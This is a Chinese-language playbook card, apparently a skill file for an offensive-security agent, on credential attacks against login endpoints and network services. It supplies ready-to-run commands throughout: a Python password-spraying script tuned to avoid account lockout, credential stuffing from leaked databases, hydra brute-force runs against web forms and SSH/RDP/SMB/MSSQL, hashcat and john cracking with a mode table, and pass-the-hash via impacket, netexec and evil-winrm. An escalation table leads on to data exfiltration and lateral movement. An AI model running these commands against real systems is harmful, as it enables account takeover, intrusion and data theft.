---
name: credential-attack
description: >-
  拿到账号面之后的凭据试打工序。触发：已有登录口/账号表/哈希、要试默认口令、
  要喷洒、要撞库、要把 hashcat 模式选对、或哈希脱不出来想换 PtH。
  产出：可登录的凭据（每条带登录回显）+ 离线破解结论 + 走 PtH 的替代路径。
group: auth
chain_stage: ② 认证面·凭据试打
absorbed:
  - auth-brute
  - admin-credential-hunt（默认口令与短字典段）
  - 默认口令表
  - hashcat 模式表
version: 1.0.0
---

# 凭据攻击（在线试打与离线破解）

## 一、触发信号

- 手上有登录口（`/admin/login`、`/api/auth/token`、`ssh:22`、`rdp:3389`、`mssql:1433`），账号面已测绘，缺口令。
- 有账号表不知道密码，或有口令不知道账号。
- 有哈希（`$6$`、`$2y$`、NTLM、NetNTLMv2、`$krb5tgs$`），要判「脱得出来还是直接 PtH」。
- 有人催「跑个大字典」——这句本身就是信号：先按下面的顺序把更高 ROI 的刀走完。

## 二、判据四档

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 用该凭据**实际登录成功一次**（后台进到管理壳、`ssh` 出 shell、`mysql -e 'select 1'` 回行），且与「必然失败凭据」的基线响应有差异 | 目标 + 账号 + 明文 + 登录回显原文 |
| `unverified` | 拿到明文/哈希未登录验证，或只拿到 302 没跟到落地页 | 只进台账，不进报告 |
| `hint` | 只有用户名规律、只有哈希格式、只有配置里的 `${DB_PASS}` 引用 | 来源文件 + 行号 |
| `false-positive` | 响应是 catch-all（不存在路径也回同一页）、WAF 页、CDN 502、占位符口令（`changeme`/`xxxx`/`${VAR}`） | 排除原因 + 基线请求 |

硬门槛：① 成功**不是看 200**，同模板 SPA 对所有未知路径回同一 `index.html`，一律与「必然失败」基线做差；② `locked=true`/`429`/`账户锁定10分钟` 出现即停，不 sleep、不换 IP 重撞同一账号；③ 在线爆破排最后：默认口令 → 泄露面取密码 → 认证绕过 → 未授权接口 → 自助注册 → 短字典（到此为止）。

## 三、命令

### 3.1 短字典纪律（先立规矩）

```bash
printf '%s\n' 'admin:admin' 'admin:admin123' 'admin:Admin@123' 'admin:123456' \
  'root:root' 'root:toor' 'test:test123' 'administrator:Admin@123' > /tmp/short.txt
wc -l /tmp/short.txt      # ≤30 行，硬上限；一轮打完立刻切面
```

默认口令查产品本身，不靠猜：Nacos `nacos/nacos`、Grafana `admin/admin`、Tomcat manager `tomcat/tomcat`、Jenkins 初始码在 `/var/jenkins_home/secrets/initialAdminPassword`、Druid 与 `actuator` 常无鉴权。产品有专卡的走专卡。

### 3.2 喷洒：一账号一发（比一号多口令安全一个量级）

```bash
python3 - <<'PY'
import requests, time
URL="https://<TARGET>/api/admin/login"; H={"Content-Type":"application/json"}
USERS=[l.strip() for l in open("/tmp/users.txt") if l.strip()]
base=requests.post(URL,json={"username":"zq7x9k2m4p","password":"Zz9!aa11"},headers=H,timeout=15).text
for pw in ["Admin@123","admin123","Aa123456","P@ssw0rd","12345678"]:      # 每轮只换一个口令维度
    for u in USERS:
        r=requests.post(URL,json={"username":u,"password":pw},headers=H,timeout=15)
        if r.text!=base: print("CAND",u,pw,r.status_code,r.text[:150])
        if any(k in r.text for k in ("锁定","频繁","429","try again")): print("LOCK-STOP"); raise SystemExit
        time.sleep(0.25)
PY
```

纪律：**同一账号在一次喷洒里只消耗 1 次尝试**，整轮不锁死任何号；每轮换一个口令维度（默认 → 品牌衍生 → 年份），而不是换更大的字典。锁定阈值与记账键先在 `auth-oracle-enum` 量完。

### 3.3 撞库：泄露库定向，不是大字典

```bash
grep -iE '@<TARGET_DOMAIN>' /path/to/leak.txt | awk -F: '{print $1":"$2}' | sort -u > /tmp/cand.txt
wc -l /tmp/cand.txt; head -3 /tmp/cand.txt      # 先验格式与条数，再按 3.2 的 harness 一账号一发投
```

泄露库里的老口令往往就是当前口令，一发就中；打第二发才是浪费窗口。

### 3.4 HTTP 表单与 OAuth2 password grant

```bash
curl -sk "https://<TARGET>/admin/login" | grep -oE 'name="[a-zA-Z_]+"' | sort -u   # 契约别猜
hydra -L /tmp/users.txt -P /tmp/short.txt <TARGET> https-post-form \
  "/admin/login:username=^USER^&password=^PASS^:F=用户名或密码错误" -t 4 -f -V
# OAuth2 password grant 必须 form-urlencoded；发 JSON 会永远回「用户名或密码错误」
curl -sk -X POST "https://<TARGET>/api/auth/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'grant_type=password&username=<USER>&password=<PASS>'
```

新注册账号密码确定正确却登不进时，**先怀疑 content-type，不要怀疑密码**（这是全假阴性的第一大原因）。

### 3.5 服务端口在线试打

```bash
for S in ssh ftp mssql mysql; do hydra -L /tmp/users.txt -P /tmp/short.txt $S://<TARGET_IP> -t 3 -f; done
hydra -L /tmp/users.txt -P /tmp/short.txt rdp://<TARGET_IP> -t 2 -f
netexec smb <TARGET_IP> -u /tmp/users.txt -p /tmp/short.txt --continue-on-success
```

RDP/SMB 默认按账号锁（常见 5 次/30 分钟），`-t` 压到 2 且只用 ≤10 行口令。

### 3.6 离线破解：先把模式选对

| 哈希形态 | `-m` | 哈希形态 | `-m` |
|---|---|---|---|
| `$2a/$2b/$2y` bcrypt | `3200` | `$6$` sha512crypt | `1800` |
| `$1$` md5crypt | `500` | `$5$` sha256crypt | `7400` |
| `$P$/$H$` phpass | `400` | 32 位 hex（NTLM） | `1000` |
| LM | `3000` | NetNTLMv1 / v2 | `5500` / `5600` |
| `$krb5tgs$23$` | `13100` | `$krb5asrep$23$` | `18200` |
| `$DCC2$` | `2100` | JWT HS256 | `16500` |
| MySQL 4.1+ `*HEX` | `300` | WPA EAPOL/PMKID | `22000` |

```bash
hashid '<HASH>'; haiti '<HASH>'                                   # 先识别
hashcat -m 1000 -a 0 /tmp/ntlm.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule -O
john --wordlist=/usr/share/wordlists/rockyou.txt --format=sha512crypt /tmp/shadow.txt
hashcat -m 3200 -a 0 /tmp/bcrypt.txt /tmp/target_words.txt -O     # bcrypt 只投定向字典
```

**先做已知明文自检**：拿自己造的、已知口令的哈希跑一遍，模式对了才继续，否则整晚算力打在错的模式上。

### 3.7 脱不出来就改走 PtH（不算失败，算换路）

```bash
netexec smb <CIDR> -u <USER> -H <NTLM> --continue-on-success
impacket-psexec <DOMAIN>/<USER>@<TARGET_IP> -hashes :<NTLM>
impacket-wmiexec <DOMAIN>/<USER>@<TARGET_IP> -hashes :<NTLM>
evil-winrm -i <TARGET_IP> -u <USER> -H <NTLM>
export KRB5CCNAME=/tmp/<USER>.ccache && impacket-smbclient -k -no-pass <TARGET>.<DOMAIN>
```

判据：`STATUS_LOGON_FAILURE` = 凭据不对；`STATUS_ACCESS_DENIED` = 凭据对、权限不够（记 `confirmed` 的凭据，权限另算）。

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 后台管理员可登录 | 建自己的入口 + 导出数据 | `account-takeover-chain` / `api-data-exfil` |
| 一组同口令跨多台主机 | 批量验证并标管理员登录面 | `lateral-movement` |
| 数据库凭据 | 只读验证 → 导 schema → 评估全量 | `db-privesc` → `api-data-exfil` |
| 域账号且未锁定 | 先测阈值再喷洒，然后看委派 | `ad-attack` |
| 只拿到哈希脱不出来 | PtH / PttT，不靠明文 | `lateral-movement` |
| 密码对了但卡 6 位 OTP | 别再撞密码 | `mfa-bypass` |
| 登录后是 JWT | 判签发/撤权/旧票 | `jwt-abuse` / `session-token-lifecycle` |

## 五、常见假阴性

1. **Content-Type 错**：OAuth2 password grant / FastAPI `/auth/token` 发 JSON 永远回「用户名或密码错误」。
2. **字段名靠猜**：RuoYi 系验证码字段叫 `validateCode` 不是 `captcha`；用错字段名的每一发都在消耗按账号记账的配额。
3. **验证码字段存在 ≠ 真校验**：传空 `captcha` 仍进凭据判定，别把「要过码」写进计划把可行性判死。
4. **锁定期间正确口令也失败**：锁校验在验密之前，别读成「口令不对」。
5. **限速期的 502 被当口令错**：整批假阴性、真命中被埋，502/空响应要重新入队。
6. **同账号跨入口共用锁**：域名与源站 IP 直连是同一个计数器，直连只绕 CDN、不绕锁。
7. **哈希脱不出来就写「拿不到」**：NTLM/票据根本不需要脱，先试 PtH 再谈破解。

## 六、清理与留痕

- 凭据落库写「目标 + 账号 + 明文/哈希 + 验证命令 + 回显」；报告只收 `confirmed`，`unverified` 留台账。
- `/tmp/short.txt`、`/tmp/users.txt`、泄露库切片用完 `shred -u`；落盘统一在 `runs/`，不进仓库。
- 每轮喷洒落 `runs/spray-<target>-<ts>.jsonl`（`user/pw/status/text/t`），便于复盘从第几发开始锁。
- 撞库只用授权内的泄露数据，且只打账号面，不因库里带口令就去撞第三方服务；出口走 `<VPS>` 上的受控代理、收信落点用 `<COLLAB>`，跑完都关掉。
- 收尾把被锁账号与到期时间写进交付说明，避免交接后重复踩锁。

## 七、与相邻卡分工

- `auth-oracle-enum`：**前置**。账号表、锁定阈值、记账键、字段名都在那边产出，本卡不做枚举。
- `admin-credential-hunt`：找密码去哪找（`.env`/heapdump/日志/`actuator`）在那边，本卡只管「拿到之后怎么试」。
- `mfa-bypass`：密码对了但过不了第二因子，转那边，不要加大字典。
- `lateral-movement`：PtH/票据的横向面在那边，本卡只给到「怎么绕开破解」。
- `opsec-hygiene`：噪声预算、锁定代价、出口分离的账在那边核。
